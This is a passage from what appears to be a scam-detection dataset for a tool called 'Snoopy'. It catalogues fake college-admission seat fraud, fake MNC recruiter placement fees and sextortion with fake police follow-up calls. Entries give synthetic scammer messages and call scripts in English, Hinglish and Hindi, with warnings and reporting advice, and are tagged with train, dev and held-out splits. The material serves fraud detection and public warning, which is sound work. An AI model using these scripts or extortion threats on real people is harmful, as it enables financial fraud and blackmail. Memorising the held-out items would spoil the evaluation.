    keywords_hi: ['मैनेजमेंट कोटा पक्की सीट', 'बिना काउंसलिंग डायरेक्ट एडमिशन', 'सीट ब्लॉकिंग अमाउंट भेजें', 'एनआरआई कोटा में एडजस्टमेंट', 'नकली प्रोविजनल एडमिशन लेटर', 'किसी को मत बताना', 'कंसल्टेंसी ऑफिस बंद मिला'],
    weighted_keywords: [
      { term: 'seat-blocking amount', lang: 'en', weight: 0.92 },
      { term: 'management quota', lang: 'en', weight: 0.85 },
      { term: 'provisional admission letter', lang: 'en', weight: 0.86 },
      { term: 'direct admission bina counselling', lang: 'hinglish', weight: 0.92 },
      { term: 'seat blocking amount aaj bhejo', lang: 'hinglish', weight: 0.92 },
      { term: 'बिना काउंसलिंग डायरेक्ट एडमिशन', lang: 'hi', weight: 0.92 },
      { term: 'सीट ब्लॉकिंग राशि आज जमा करें', lang: 'hi', weight: 0.92 }
    ],
    benign_lookalikes: [
      'Official state/MCC centralized counselling allotment letter verified directly on mcc[.]nic[.]in or the university’s official .edu/.ac.in portal.',
      'Fee payment made strictly to the university’s verified institutional account after physical verification on campus.'
    ],
    hi_user_reports: [
      'एक एजेंट ने सजा हुआ ऑफिस दिखाया और मैनेजमेंट कोटा से एमबीबीएस की पक्की सीट दिलाने के नाम पर हमसे Rs. 15,00,000 डोनेशन लेकर कॉलेज की मुहर वाला नकली लेटर थमा दिया।',
      'पैसे ट्रांसफर करने के बाद ऑफिस बंद मिला और कॉलेज प्रशासन ने बताया कि हमारे नाम से कोई एडमिशन नहीं हुआ है।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: 'Direct MBBS/BTech admission under management quota—low NEET score accepted, 2 seats left!', cues: ['too_good_to_true', 'urgency'], intervention: 'All genuine medical and regulated admissions follow centralized official counselling.', risk: 'medium' },
      { phase: 'trust_building', phrase: 'Visit our consultancy cabin or check our portal hxxps://kaveri-med-admission[.]example/seat.', cues: ['lookalike_domain', 'social_proof'], intervention: 'Verify university recognition on ugc.gov.in / nmc.org.in and visit the actual campus directly.', risk: 'high' },
      { phase: 'pretext_setup', phrase: 'Do not discuss with anyone—these NRI seats close at 5 PM. Transfer Rs. 2,50,000 to block the seat.', cues: ['secrecy', 'deadline', 'advance_fee'], intervention: 'Secrecy demands ("do not tell anyone") and same-day payment deadlines are classic fraud cues.', risk: 'critical' },
      { phase: 'extraction', phrase: 'Attached is your sealed Provisional Admission Letter; remit balance Rs. 12,50,000 before document verification.', cues: ['fake_document', 'escalation_chain', 'payment_request'], intervention: 'Never pay fees into a personal or third-party consultancy account.', risk: 'critical' },
      { phase: 'drain_and_exit', phrase: 'Counselling round failed—pay Rs. 1,00,000 documentation clearance for refund (office vacated).', cues: ['escalation_chain'], intervention: 'Stop all payments immediately, preserve forged letters and bank details, and file a police/1930 complaint.', risk: 'critical' }
    ],
    repaired_samples: [
      { stage_no: 1, source_type: 'scammer_message', text: 'Congratulations! Confirmed MBBS seat at Kaveri Institute of Medical Sciences under management quota. Only 2 seats left. Pay seat-blocking amount Rs. 2,50,000 today to the account shared below. Direct admission, no counselling needed.', signals: ['too_good_to_true', 'advance_fee', 'urgency'], next: 'Agent follows up by phone pressing for secrecy and a same-day transfer.', interv: 'Verify all medical/management quota seats solely through official MCC or state counselling portals.' },
      { stage_no: 3, source_type: 'scammer_call_script', text: 'I am calling from the admission cell of Kaveri Medical College. Your daughter’s NEET score is low, but we can adjust her under NRI quota. Do not discuss this with anyone, these seats are unofficial. Transfer Rs. 5,00,000 before 5 PM.', signals: ['authority_impersonation', 'secrecy', 'deadline', 'payment_request'], next: 'Agent issues a forged sealed letter and asks for the remaining Rs. 10-15 lakh.', interv: 'Hang up and call the college’s official campus telephone listed on its genuine .ac.in/.edu website.' },
      { stage_no: 4, source_type: 'scammer_message', text: 'From: admissions@kaveri-med-portal[.]example | Subject: Provisional Admission Letter - MBBS 2026. Dear Parent, your seat ID KM-202641 is provisionally locked under UGC/NMC norms. Remit the balance tuition amount of Rs. 12,50,000 to our consultancy account within 24 hours to finalize document verification.', signals: ['lookalike_domain', 'fake_document', 'escalation_chain', 'deadline'], next: 'Once balance is paid, the consultancy shuts its office and phones go dead.', interv: 'Never pay college fees to a consultancy account; verify the reference number directly at the college campus.' }
    ],
    extra_samples: [
      { stage_no: 2, lang: 'en', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Sir, please check our official portal hxxps://medseat-allotment[.]example/status and review the attached allotment screenshot from last batch. Visit our Sector 14 office today at 3 PM to lock the seat.', signals: ['lookalike_domain', 'fake_document', 'social_proof'], next: 'At the temporary office, agents demand immediate cash or RTGS seat-blocking fee.', interv: 'Inspect the domain carefully and never rely on a rented office outside campus.' },
      { stage_no: 0, lang: 'en', channel: 'other', source_type: 'user_report', split: 'held_out_synthetic', text: 'An education agent showed us a furnished office and promised a direct MBBS seat under management quota. We transferred Rs. 15,00,000 and received a stamped letter, but later the college confirmed it was completely forged.', signals: ['fake_document', 'advance_fee', 'authority_impersonation'], next: 'Agent vanishes or stalls with fake refund promises.', interv: 'Preserve the forged letter, bank RTGS/UPI receipts, and report to local police and 1930.' },
      { stage_no: 1, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'MBBS aur BTech mein direct management quota admission available hai, kam score pe bhi seat pakki! Sirf 2 seat bachi hain, aaj Rs. 2,00,000 blocking amount bhej ke seat lock karein.', signals: ['too_good_to_true', 'advance_fee', 'urgency'], next: 'Payment ke baad nakli provisional letter bhej kar baaki fees maangi jayegi.', interv: 'Official counselling ke bina koi direct seat guarantee nahi hoti; savdhaan rahein.' },
      { stage_no: 3, lang: 'hinglish', channel: 'phone_call', source_type: 'scammer_call_script', split: 'dev', text: 'Sir main college admission desk se bol raha hoon, aapke bete ki seat NRI quota mein adjust ho rahi hai. Yeh baat kisi se share mat karna aur shaam 5 baje se pehle Rs. 4,50,000 transfer kar dijiye.', signals: ['authority_impersonation', 'secrecy', 'deadline'], next: 'Consultancy account mein paisa jaane ke baad phone band ho jayega.', interv: 'Kisi agent ke personal ya consultancy account mein admission fees mat bhejein.' },
      { stage_no: 1, lang: 'hi', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'कम नीट स्कोर वालों के लिए भी मैनेजमेंट कोटा में पक्की एमबीबीएस सीट उपलब्ध है। केवल 2 सीटें बाकी हैं, आज ही लिंक hxxps://admission-quota[.]example/book पर Rs. 2,50,000 जमा कर सीट ब्लॉक करें।', signals: ['too_good_to_true', 'advance_fee', 'link_click'], next: 'एडवांस लेने के बाद मुहर लगा नकली लेटर देकर पूरी फीस वसूली जाएगी।', interv: 'बिना आधिकारिक काउंसलिंग के सीधी सीट के किसी भी दावे पर विश्वास न करें।' },
      { stage_no: 4, lang: 'hi', channel: 'email', source_type: 'scammer_message', split: 'held_out_synthetic', text: 'विषय: प्रोविजनल एडमिशन लेटर 2026। आपका प्रवेश पत्र संलग्न है। दस्तावेज़ सत्यापन से पहले शेष Rs. 10,00,000 आज शाम तक कंसल्टेंसी खाते में जमा करें, अन्यथा सीट रद्द हो जाएगी।', signals: ['fake_document', 'escalation_chain', 'deadline'], next: 'भुगतान होते ही एजेंट गायब हो जाएगा और कॉलेज प्रवेश से इनकार कर देगा।', interv: 'पैसे केवल कॉलेज के आधिकारिक परिसर और सत्यापित संस्थान खाते में ही जांच के बाद दें।' },
      { stage_no: 0, lang: 'hi', channel: 'other', source_type: 'user_report', split: 'train', text: 'एजेंट ने हमें सजा-धजा ऑफिस दिखाया और कॉलेज की मुहर लगा एडमिशन लेटर दिया, इसलिए हमने Rs. 15,00,000 दे दिए। बाद में पता चला ऑफिस बंद हो चुका है और कॉलेज में कोई सीट नहीं थी।', signals: ['fake_document', 'advance_fee', 'authority_impersonation'], next: 'तत्काल पुलिस और साइबर सेल की सहायता आवश्यक है।', interv: 'बैंक ट्रांसफर रसीद और नकली पत्र के साथ तुरंत नजदीकी थाने व 1930 पर शिकायत करें।' },
      { stage_no: 5, lang: 'en', channel: 'email', source_type: 'scammer_message', split: 'train', text: 'From: desk@kaveri-med-portal[.]example | Notice: Round 2 allotment failed due to portal maintenance. Your refund is queued after counselling; remit Rs. 75,000 file-closure fee today to release funds.', signals: ['escalation_chain', 'advance_fee', 'lookalike_domain'], next: 'Consultancy closes its rented office and switches off all numbers.', interv: 'Do not pay refund-clearance fees; file a police complaint and report on 1930.' }
    ],
    warning: {
      en: 'This closely matches a Fake Coaching/Admission Seat Scam pattern. Snoopy flags pattern risk rather than certainty, but no agent can sell guaranteed medical or university seats outside official counselling or into personal consultancy accounts. Verify directly with UGC/MCC and the real college.',
      hinglish: 'Yeh message ya call Fake Admission Seat Scam pattern se milta-julta lag raha hai. Official counselling ke bahar ya personal consultancy account mein paisa lekar koi guaranteed seat nahi milti. Direct college campus aur UGC/MCC portal se verify karein.',
      hi: 'यह संदेश नकली कॉलेज एडमिशन सीट घोटाले के पैटर्न से मेल खाता है। आधिकारिक काउंसलिंग के बाहर या किसी कंसल्टेंसी के निजी खाते में पैसे लेकर पक्की सीट नहीं मिल सकती। कृपया सीधे यूजीसी/एमसीसी और संबंधित कॉलेज से पुष्टि करें।'
    },
    preventive_actions: [
      'Never pay seat-blocking donations or fees to a personal or consultancy bank account.',
      'Verify institutions on ugc.gov.in and admissions strictly through official MCC/state counselling portals.',
      'Treat "do not tell anyone" secrecy requests and 5 PM payment deadlines as red flags.'
    ],
    recovery: [
      'Cease all further payments immediately, including supposed refund-processing fees.',
      'Notify your bank immediately to trace/freeze beneficiary accounts and preserve all receipts and letters.'
    ],
    reporting: [
      'Call National Cyber Crime Helpline 1930 and report at cybercrime.gov.in.',
      'File an FIR at your local police station with the office address, agent phone numbers, and forged admission letter.'
    ],
    extra_cross_refs: [
      { scam_id: 4, relation: 'shared_pretext' }
    ],
    likely_next: [25, 6],
    extra_sources: []
  },

  25: {
    aliases: ['Fake MNC HR Placement Scam', 'Backdoor Job Offer-Letter Fraud', 'Fake Genpact/TCS Recruiter Scam', 'नकली जॉब प्लेसमेंट और एचआर स्कैम'],
    category: 'employment_fake_recruiter',
    taxonomy: { domain: 'employment', vector: 'whatsapp', fraud_type: 'fake_hr_backdoor_placement_fee', impersonated_entity_type: 'employer' },
    risk_level: 'high',
    severity: { financial_impact: 'critical', identity_risk: 'high', urgency_pressure: 'high', target_vulnerability: ['job_seekers', 'fresh_graduates', 'laid_off_workers'] },
    profile: {
      what_it_is: 'Fraudsters pose as HR executives of major MNCs like Genpact, HCL, or Enquero on WhatsApp, LinkedIn, or lookalike domains. After conducting sham video interviews and issuing forged offer letters, they collect Rs. 44,000 to Rs. 3.2 lakh in backdoor placement, training, or laptop deposits, delay salaries, and send fake termination letters.',
      summary: 'Impersonated MNC recruiters run sham video interviews, issue forged offer letters from lookalike domains, and steal lakhs as placement or training deposits.',
      boundaries: {
        includes: ['Fake MNC HR personas on WhatsApp/email issuing forged offer letters', 'Lookalike corporate domains (e.g., genpact-careers[.]example) demanding placement/laptop/training deposits', 'Sham video interviews followed by fake onboarding and no salary'],
        excludes: ['Student Google-Form internship scams (#22)', 'Prepaid daily task-rating Telegram jobs (#9)', 'Overseas visa/work-permit job fraud (#6)'],
        closest_confusable_scam_ids: [4, 5, 6, 9, 22]
      },
      how_it_unfolds: 'A recruiter messages on WhatsApp claiming the candidate’s CV was shortlisted by a well-known MNC. One or two video interviews follow, a realistic letterhead offer arrives from a lookalike domain, and the candidate is pressured to pay a refundable training, laptop, or backdoor placement fee to activate their employee ID before losing contact.',
      updated_variants: ['Lookalike corporate career domains with valid-looking HR signatures', 'Sham rented-office onboarding sessions with fake employee IDs', 'Escalation from placement fee into fake salary-account KYC or task deposits'],
      how_it_was_exposed: 'Reported in The Hindu (Cyberabad ₹3.20 lakh Genpact/Enquero fake offer arrest), Times of India (Indore ₹44,000 data-entry recruitment fraud), Economic Times (Delhi ₹11 lakh job scam), and I4C Job Scam Advisory.',
      actor_profile: 'Organized fake-consultancy and HR-impersonation syndicates using lookalike domains and temporary offices.',
      typical_targets: ['freshers', 'it_and_bpo_job_seekers', 'unemployed_professionals'],
      typical_channels: ['whatsapp', 'email', 'phone_call', 'job_portal'],
      scammer_goal: 'Large upfront placement, training, or equipment deposit theft',
      what_they_steal: ['placement_and_training_deposits', 'pan_aadhaar_and_bank_kyc'],
      artifacts_requested: ['placement_fee', 'training_deposit', 'pan_aadhaar_scan', 'offer_activation_payment']
    },
    tactic_tags: ['brand_impersonation', 'lookalike_domain', 'fake_document', 'advance_fee', 'escalation_chain', 'urgency', 'personal_data_request', 'off_platform_move'],
    psychological_triggers: ['career_desperation', 'brand_authority', 'sunk_cost', 'urgency'],
    keywords_hinglish: ['hr executive shortlisted', 'offer letter aa gaya', 'backdoor placement fee', 'refundable training deposit', 'laptop deposit bhejo', 'salary nahi aayi', 'joining kit charge'],
    keywords_hi: ['नकली एचआर रिक्रूटर', 'जॉब ऑफर लेटर फ्रॉड', 'प्लेसमेंट या ट्रेनिंग डिपॉजिट', 'बैकडोर जॉब फीस', 'लैपटॉप सिक्योरिटी चार्ज', 'सैलरी नहीं मिली टर्मिनेशन लेटर', 'कंपनी जैसा नकली ईमेल डोमेन'],
    weighted_keywords: [
      { term: 'backdoor placement', lang: 'en', weight: 0.94 },
      { term: 'refundable training deposit', lang: 'en', weight: 0.92 },
      { term: 'placement processing amount', lang: 'en', weight: 0.90 },
      { term: 'training deposit pehle salary mein refund', lang: 'hinglish', weight: 0.92 },
      { term: 'offer letter activate karne ke liye paisa', lang: 'hinglish', weight: 0.90 },
      { term: 'ट्रेनिंग या लैपटॉप डिपॉजिट जमा करें', lang: 'hi', weight: 0.92 },
      { term: 'ज्वाइनिंग के नाम पर प्लेसमेंट फीस', lang: 'hi', weight: 0.92 }
    ],
    benign_lookalikes: [
      'Genuine corporate recruitment sent from the company’s verified domain after interviews listed on its official careers portal, with zero fees requested.',
      'Employer shipping a company laptop directly via corporate IT without asking the candidate for a security deposit.'
    ],
    hi_user_reports: [
      'व्हाट्सएप पर एक महिला ने खुद को बड़ी कंपनी की एचआर बताकर वीडियो इंटरव्यू लिया और लेटरहेड पर ऑफर लेटर भेजा, फिर बैकडोर प्लेसमेंट फीस के नाम पर Rs. 3,20,000 ले लिए।',
      'ज्वाइनिंग के बाद कोई सैलरी नहीं आई और पूछने पर उन्होंने टर्मिनेशन लेटर भेजकर नंबर बंद कर दिया।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: 'Hi, I am Priyanka from MNC HR. Your profile is shortlisted—interview tomorrow, salary Rs. 55,000/month.', cues: ['brand_impersonation', 'off_platform_move'], intervention: 'Verify recruiter emails and job requisitions directly on the company’s official careers website.', risk: 'medium' },
      { phase: 'trust_building', phrase: 'Congratulations on clearing the video round! Check your offer letter from hr@genpact-careers[.]example.', cues: ['lookalike_domain', 'fake_document'], intervention: 'Inspect the exact email domain; hyphenated or extra-word domains are often lookalikes.', risk: 'high' },
      { phase: 'extraction', phrase: 'Pay the refundable training/laptop deposit of Rs. 25,000 today to activate your employee ID before the seat goes to someone else.', cues: ['advance_fee', 'deadline', 'payment_request'], intervention: 'Legitimate employers never ask candidates to pay for training, laptops, or employee ID activation.', risk: 'critical' },
      { phase: 'escalation', phrase: 'Your onboarding is confirmed, but payroll needs Rs. 40,000 document verification clearance before first salary.', cues: ['escalation_chain', 'personal_data_request'], intervention: 'Stop paying immediately; real payroll departments never deduct or demand clearance fees upfront.', risk: 'critical' },
      { phase: 'drain_and_exit', phrase: 'Termination letter issued due to audit hold; HR number and lookalike domain unreachable.', cues: ['fake_document'], intervention: 'Preserve the forged offer letter, email headers, and payment UTRs, and report to 1930.', risk: 'critical' }
    ],
    repaired_samples: [
      { stage_no: 1, source_type: 'scammer_message', text: 'Hi, I am Priyanka from Genpact HR. Your profile is shortlisted for the Senior Process Associate role. Video interview is tomorrow on hxxps://genpact-interview[.]example/meet. Salary Rs. 48,000 per month. Confirm your interest and keep your documents ready.', signals: ['brand_impersonation', 'lookalike_domain', 'off_platform_move'], next: 'Sham video interview leads to a forged offer letter and placement-fee demand.', interv: 'Verify the job opening and recruiter domain on the official company careers page.' },
      { stage_no: 2, source_type: 'scammer_message', text: 'From: hr@genpact-careers[.]example | Subject: Offer Letter - Senior Process Associate (offer.pdf). Congratulations, your joining date is 18 May 2026. Pay the placement processing amount of Rs. 35,000 to the account below to activate your employee ID.', signals: ['lookalike_domain', 'fake_document', 'advance_fee'], next: 'Recruiter calls to rush payment with a refundable-deposit promise.', interv: 'No genuine MNC charges a fee to activate an employee ID or issue an offer letter.' },
      { stage_no: 3, source_type: 'scammer_call_script', text: 'Sir, your offer is confirmed, but the company needs a refundable training deposit of Rs. 44,000. Pay today to 98xxxxxx12 or the seat will go to another candidate. You can claim it back with your first salary.', signals: ['advance_fee', 'deadline', 'payment_request'], next: 'Fake onboarding continues while salaries are stalled and extra fees are demanded.', interv: 'Hang up; real jobs pay you—you never pay a deposit to get hired.' }
    ],
    extra_samples: [
      { stage_no: 4, lang: 'en', channel: 'email', source_type: 'scammer_message', split: 'train', text: 'From: onboarding@corp-hr-desk[.]example | Employee ID EMP482910 generated. To dispatch your laptop and unlock your payroll account, remit Rs. 18,500 refundable equipment deposit within 24 hours.', signals: ['lookalike_domain', 'escalation_chain', 'advance_fee'], next: 'After payment, salary is delayed and a fake termination letter is sent.', interv: 'Do not pay equipment or verification deposits; verify directly with the company’s official HR.' },
      { stage_no: 0, lang: 'en', channel: 'other', source_type: 'user_report', split: 'held_out_synthetic', text: 'An HR caller interviewed me on video, sent an offer letter from a lookalike company domain, and took Rs. 3,20,000 as a backdoor placement fee before sending a fake termination letter.', signals: ['brand_impersonation', 'fake_document', 'advance_fee'], next: 'Consultancy shuts down or blocks communication.', interv: 'Keep all email headers, video call logs, and bank UTRs and report on 1930 and cybercrime.gov.in.' },
      { stage_no: 2, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Congratulations! Aapka interview clear ho gaya hai aur offer letter hxxps://hr-offer-portal[.]example/doc pe ready hai. Joining kit aur employee ID ke liye Rs. 25,000 refundable deposit aaj bhej dein.', signals: ['fake_document', 'advance_fee', 'link_click'], next: 'Deposit dene ke baad salary ke naam par aur charges maange jayenge.', interv: 'Offer letter ya joining kit ke liye ek rupaya bhi deposit mat bhejein.' },
      { stage_no: 3, lang: 'hinglish', channel: 'phone_call', source_type: 'scammer_call_script', split: 'dev', text: 'Sir aapka selection final hai, bas backdoor placement aur training fee Rs. 45,000 aaj shaam tak bhej dijiye, pehli salary mein poora refund mil jayega warna slot kisi aur ko de denge.', signals: ['advance_fee', 'deadline', 'urgency'], next: 'Paise bhejne ke baad HR number block ya switch off ho jayega.', interv: 'Kisi bhi recruiter ko backdoor placement ya training fee mat dein.' },
      { stage_no: 1, lang: 'hi', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'नमस्ते, मैं एचआर टीम से बोल रही हूं। आपका रिज्यूमे Rs. 50,000 मासिक वेतन वाले पद के लिए शॉर्टलिस्ट हुआ है। कल के इंटरव्यू के लिए लिंक hxxps://careers-hr-desk[.]example/apply पर जानकारी भरें।', signals: ['brand_impersonation', 'link_click', 'off_platform_move'], next: 'फर्जी इंटरव्यू के बाद ऑफर लेटर भेजकर ज्वाइनिंग शुल्क मांगा जाएगा।', interv: 'नौकरी के प्रस्ताव की पुष्टि कंपनी की आधिकारिक वेबसाइट पर जाकर ही करें।' },
      { stage_no: 3, lang: 'hi', channel: 'phone_call', source_type: 'scammer_call_script', split: 'held_out_synthetic', text: 'सर, आपका ऑफर लेटर तैयार है लेकिन लैपटॉप और ट्रेनिंग के लिए Rs. 30,000 रिफंडेबल सिक्योरिटी जमा करनी होगी, यह राशि पहले वेतन के साथ वापस मिल जाएगी।', signals: ['advance_fee', 'payment_request', 'urgency'], next: 'भुगतान करने पर न तो वेतन मिलेगा और न ही पैसे वापस आएंगे।', interv: 'नौकरी देने के नाम पर कोई भी सुरक्षा या प्रशिक्षण शुल्क न दें।' },
      { stage_no: 0, lang: 'hi', channel: 'other', source_type: 'user_report', split: 'train', text: 'वीडियो इंटरव्यू और कंपनी के लेटरहेड पर ऑफर लेटर देखकर मैंने Rs. 44,000 ट्रेनिंग फीस दे दी। बाद में पता चला कि ईमेल डोमेन नकली था और कोई नौकरी नहीं थी।', signals: ['lookalike_domain', 'fake_document', 'advance_fee'], next: 'तत्काल बैंक और साइबर पोर्टल पर शिकायत करना आवश्यक है।', interv: 'ऑफर लेटर, ईमेल और भुगतान रसीद के साथ 1930 और cybercrime.gov.in पर रिपोर्ट करें।' },
      { stage_no: 5, lang: 'en', channel: 'email', source_type: 'scammer_message', split: 'train', text: 'From: hr@genpact-careers[.]example | Subject: Termination & Hold Notice. Due to unverified documentation, your employee ID is deactivated and salary release is permanently withheld.', signals: ['fake_document', 'lookalike_domain'], next: 'Fake HR persona blocks the candidate and vacates the temporary office.', interv: 'Save the forged termination/offer letters and report all bank accounts to 1930.' }
    ],
    warning: {
      en: 'This closely matches a Fake Recruiter / Placement Scam pattern. Snoopy highlights pattern risk rather than certainty, but real companies never charge placement, training, laptop, or document-verification fees to hire candidates. Confirm offers on the company’s official careers domain.',
      hinglish: 'Yeh message ya call Fake Recruiter / Placement Scam pattern se milta-julta lag raha hai. Koi bhi asli company job, training, laptop ya ID activation ke liye paise nahi maangti. Company ki official website se verify karein.',
      hi: 'यह संदेश नकली रिक्रूटर और जॉब प्लेसमेंट घोटाले जैसा प्रतीत होता है। कोई भी असली कंपनी नौकरी, ट्रेनिंग, लैपटॉप या ऑफर लेटर के नाम पर पैसे नहीं मांगती। कृपया कंपनी की आधिकारिक वेबसाइट से पुष्टि करें।'
    },
    preventive_actions: [
      'Never pay a placement, registration, training, or laptop deposit for any job offer.',
      'Check the exact sender email domain against the employer’s verified corporate website.',
      'Verify interview invites directly through the company’s official HR portal.'
    ],
    recovery: [
      'Stop all payments immediately and do not pay additional clearance fees to recover earlier deposits.',
      'Contact your bank to dispute transfers and secure any PAN/Aadhaar/bank details shared.'
    ],
    reporting: [
      'Call National Cyber Crime Helpline 1930 and file a complaint at cybercrime.gov.in.',
      'Notify the impersonated company’s official security/HR team about the lookalike domain.'
    ],
    extra_cross_refs: [
      { scam_id: 4, relation: 'shared_pretext' },
      { scam_id: 5, relation: 'shared_pretext' },
      { scam_id: 6, relation: 'shared_pretext' }
    ],
    likely_next: [9, 6, 60],
    extra_sources: []
  },

  26: {
    aliases: ['Video Call Blackmail Scam', 'WhatsApp Nude Video Extortion', 'Fake Crime Branch Sextortion', 'सेक्सटॉर्शन / वीडियो कॉल ब्लैकमेल'],
    category: 'extortion_sextortion',
    taxonomy: { domain: 'romance_social', vector: 'whatsapp', fraud_type: 'intimate_video_extortion_and_police_impersonation', impersonated_entity_type: 'police_cbi' },
    risk_level: 'critical',
    severity: { financial_impact: 'high', identity_risk: 'critical', urgency_pressure: 'critical', target_vulnerability: ['all_social_users', 'men_and_youth', 'dating_app_users'] },
    profile: {
      what_it_is: 'Scammers initiate unsolicited WhatsApp or dating-app video calls using pre-recorded nude clips, capture a screen recording with the victim’s face, harvest their Facebook/Instagram friend lists, and extort repeated payments to stop the video from going viral—often following up with fake Crime Branch or YouTube takedown calls.',
      summary: 'Recorded WhatsApp/dating video calls are used to blackmail victims with viral contact leaks and fake Crime Branch arrest threats for escalating payments.',
      boundaries: {
        includes: ['Unsolicited nude video calls recorded to blackmail contacts', 'Secondary fake Crime Branch / cyber-police settlement extortion', 'Escalating deletion-fee and server-fee demands'],
        excludes: ['AI-morphed static photo blackmail without a live video call (#40)', 'Pure fake police parcel/drug digital arrest without intimate video (#7)'],
        closest_confusable_scam_ids: [7, 40, 61]
      },
      how_it_unfolds: 'An unknown account befriends the victim on a dating app, Instagram, or WhatsApp and triggers a sudden video call displaying an undressing clip while recording the victim’s screen frame. Within minutes, the clip is sent back alongside screenshots of family/friend contacts, demanding urgent UPI transfers and later pivoting to fake Crime Branch settlement calls.',
      updated_variants: ['Fake Crime Branch / CBI settlement follow-up calls', 'Dual-stage extortion posing as a YouTube/cyber-cell content deletion officer', 'AI face-swapped video call streams'],
      how_it_was_exposed: 'Documented in Times of India (Hyderabad ₹1.7L, Delhi/Mewat ₹14L Crime Branch sextortion racket, Bengaluru ₹2.2L dating-app sextortion) and I4C Cybersurakshini guidance.',
      actor_profile: 'Extortion syndicates operating rotating SIMs, stolen female personas, and fake police call scripts.',
      typical_targets: ['working_professionals', 'college_students', 'dating_app_users'],
      typical_channels: ['whatsapp', 'phone_call', 'telegram', 'dating_app', 'instagram_dm'],
      scammer_goal: 'Continuous financial extortion through fear, shame, and fake legal threats',
      what_they_steal: ['repeated_extortion_payments', 'social_contact_lists'],
      artifacts_requested: ['upi_extortion_payment', 'gift_cards', 'crypto_transfer']
    },
    tactic_tags: ['fear_threat', 'secrecy', 'urgency', 'authority_impersonation', 'escalation_chain', 'data_theft_threat', 'stolen_photos', 'stay_on_line'],
    psychological_triggers: ['shame_fear', 'panic', 'social_ruin_anxiety', 'authority_fear'],
    keywords_hinglish: ['video call record kar liya', 'contacts ko bhej dunga', 'crime branch se bol raha hoon', 'delete karne ka paisa', 'viral kar dunga', 'police case band karne ke liye'],
    keywords_hi: ['वीडियो कॉल रिकॉर्ड कर लिया', 'कॉन्टैक्ट्स को भेजने की धमकी', 'क्राइम ब्रांच के नाम पर वसूली', 'वीडियो डिलीट करने की फीस', 'ब्लैकमेल और बदनामी का डर', 'बार-बार पैसे मांगना'],
    weighted_keywords: [
      { term: 'recorded your video', lang: 'en', weight: 0.94 },
      { term: 'send it to all your facebook friends', lang: 'en', weight: 0.94 },
      { term: 'deletion fee', lang: 'en', weight: 0.90 },
      { term: 'video viral kar dunga paise bhejo', lang: 'hinglish', weight: 0.94 },
      { term: 'crime branch case settle karne ke liye', lang: 'hinglish', weight: 0.92 },
      { term: 'वीडियो कॉल रिकॉर्ड कर लिया है', lang: 'hi', weight: 0.94 },
      { term: 'परिवार और दोस्तों को भेजने की धमकी', lang: 'hi', weight: 0.92 }
    ],
    benign_lookalikes: [
      'Official police or cyber-cell communication delivered through a formal written notice or verified police station contact—never asking for money via WhatsApp to settle or delete a video.'
    ],
    hi_user_reports: [
      'व्हाट्सएप पर अनजान नंबर से वीडियो कॉल आया जिसमें स्क्रीन पर आपत्तिजनक वीडियो चल रहा था, फिर उन्होंने स्क्रीन रिकॉर्डिंग भेजकर मेरे दोस्तों को भेजने की धमकी दी और Rs. 50,000 मांगे।',
      'एक बार पैसे देने के बाद उन्होंने क्राइम ब्रांच का अधिकारी बनकर दोबारा कॉल किया और और ज्यादा पैसे मांगे।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: 'Hi handsome, saw your profile—pickup my WhatsApp video call for 1 minute!', cues: ['stolen_photos', 'off_platform_move'], intervention: 'Never answer surprise video calls from unknown numbers or new social accounts.', risk: 'medium' },
      { phase: 'capture', phrase: '[Plays pre-recorded clip while capturing victim’s face and scraping Facebook/Instagram friend list]', cues: ['data_harvest'], intervention: 'Keep your social-media friend lists private and cover your camera if answering unknown calls.', risk: 'high' },
      { phase: 'extraction', phrase: 'I recorded your video and saved your family contacts. Pay Rs. 30,000 in 30 minutes to delete it!', cues: ['fear_threat', 'secrecy', 'deadline'], intervention: 'Do NOT pay—paying confirms compliance and guarantees higher demands.', risk: 'critical' },
      { phase: 'escalation', phrase: 'This is Inspector Verma from Crime Branch; pay Rs. 50,000 deletion/settlement fee or we arrest you tonight.', cues: ['authority_impersonation', 'escalation_chain', 'stay_on_line'], intervention: 'Real police never call to demand money to delete videos or avoid arrest.', risk: 'critical' },
      { phase: 'drain_and_exit', phrase: 'Server upload still queued; pay another Rs. 40,000 from a friend’s account or it goes live.', cues: ['escalation_chain'], intervention: 'Block immediately, lock down social-media privacy, preserve screenshots, and report on 1930 / StopNCII.', risk: 'critical' }
    ],
    repaired_samples: [
      { stage_no: 3, source_type: 'scammer_message', text: 'I have recorded your video. I will send it to all your Facebook friends and your office colleagues. Pay Rs. 50,000 within 30 minutes to 98xxxxxx12 if you want it deleted. Do not block me, I have already saved all files.', signals: ['fear_threat', 'data_theft_threat', 'deadline', 'payment_request'], next: 'Paying triggers immediate demands for server deletion or fake police settlement fees.', interv: 'Do not pay; block the sender, lock your social profiles, and report to 1930.' },
      { stage_no: 4, source_type: 'scammer_call_script', text: 'This is Inspector Sharma from Crime Branch Cyber Cell. A complaint has been registered against you for obscene video content. Pay Rs. 45,000 immediately to settle the matter and remove the file, or our team will arrest you and inform your family. Stay on the call.', signals: ['authority_impersonation', 'fear_threat', 'stay_on_line', 'escalation_chain'], next: 'Fake officer keeps victim isolated on call while extracting multiple UPI transfers.', interv: 'Hang up immediately; genuine Crime Branch officers never settle cases for money over a phone call.' },
      { stage_no: 3, source_type: 'scammer_message', text: 'Your video clip is uploaded at hxxps://clip-archive-leak[.]example/view. We will publish it tonight. Send Rs. 25,000 now to 98xxxxxx45 and we delete everything. This is your last chance, do not involve police.', signals: ['fear_threat', 'link_click', 'secrecy', 'deadline'], next: 'Even after payment, extortionist reappears using a second number or fake officer script.', interv: 'Never click the blackmail link or pay; take screenshots and report at cybercrime.gov.in.' }
    ],
    extra_samples: [
      { stage_no: 1, lang: 'en', channel: 'dating_app', source_type: 'scammer_message', split: 'train', text: 'Hey, I do not check this app much. Message me on WhatsApp 98xxxxxx12 right now and let us do a quick private video call tonight.', signals: ['off_platform_move', 'stolen_photos'], next: 'Victim moves to WhatsApp where a pre-recorded clip is played and screen-recorded.', interv: 'Avoid moving newly matched strangers to personal WhatsApp numbers or live video calls.' },
